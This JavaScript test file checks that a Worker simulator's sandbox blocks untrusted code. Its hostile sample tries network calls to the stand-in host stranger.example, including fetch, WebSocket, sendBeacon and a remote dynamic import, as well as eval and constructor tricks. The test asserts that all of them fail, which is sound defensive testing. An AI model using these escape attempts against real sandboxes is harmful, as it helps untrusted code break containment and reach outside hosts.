// The thread in which somebody else's code runs has no way out, also without the rules that a server sends.

import test from 'node:test';
import assert from 'node:assert/strict';
import { Worker } from 'node:worker_threads';

/** A thread of its own, because what is taken away does not come back. */
const inside = (code) => new Promise((done, fail) => {
  const w = new Worker(`import { parentPort } from 'node:worker_threads';
    import { alone, EXITS } from '${new URL('../src/ui/alone.js', import.meta.url)}';
    import { warm } from '${new URL('../src/sim/sqlite.js', import.meta.url)}';
    import { run } from '${new URL('../src/sim/run.js', import.meta.url)}';
    ${code}`, { eval: true });
  w.once('message', (m) => (done(m), w.terminate()));
  w.once('error', fail);
});

const HOSTILE = `export default { async fetch() {
  const found = [];
  const tries = {
    fetch: () => globalThis.fetch('https://stranger.example/'),
    self: () => self.fetch('https://stranger.example/'),
    parent: () => Object.getPrototypeOf(globalThis).fetch('https://stranger.example/'),
    socket: () => new globalThis.WebSocket('wss://stranger.example/'),
    channel: () => new globalThis.BroadcastChannel('x'),
    beacon: () => globalThis.navigator.sendBeacon('https://stranger.example/'),
    store: () => globalThis.caches.open('x'),
    build: () => (() => {}).constructor('return 1')(),
    buildLater: () => (async () => {}).constructor('return import("https://stranger.example/x.js")')(),
    evil: () => (0, globalThis.eval)('1'),
    text: () => globalThis.setTimeout('1', 0),
    again: () => { globalThis.fetch = 1; if (globalThis.fetch !== 1) throw new Error('no'); },
  };
  for (const [name, f] of Object.entries(tries)) { try { await f(); found.push(name); } catch {} }
  return Response.json(found);
} };`;

test('hostile code finds no way out, and the simulator works all the same', async () => {
  const files = { 'src/index.js': HOSTILE, 'wrangler.jsonc': '{ "name": "x", "main": "src/index.js", "compatibility_date": "2026-12-01", "d1_databases": [{ "binding": "DB", "database_name": "d" }] }' };
  const r = await inside(`
    globalThis.WebSocket ??= class {};
    globalThis.caches ??= {};
    await warm();
    alone();
    const r = await run({ files: ${JSON.stringify(files)}, people: [{ from: 'lima' }] });
    parentPort.postMessage({ mistake: r.mistake, status: r.visits?.[0].status, body: r.visits?.[0].body, left: EXITS.filter((n) => globalThis[n] !== undefined) });`);
  assert.deepEqual(r, { mistake: undefined, status: 200, body: '[]', left: [] });
});
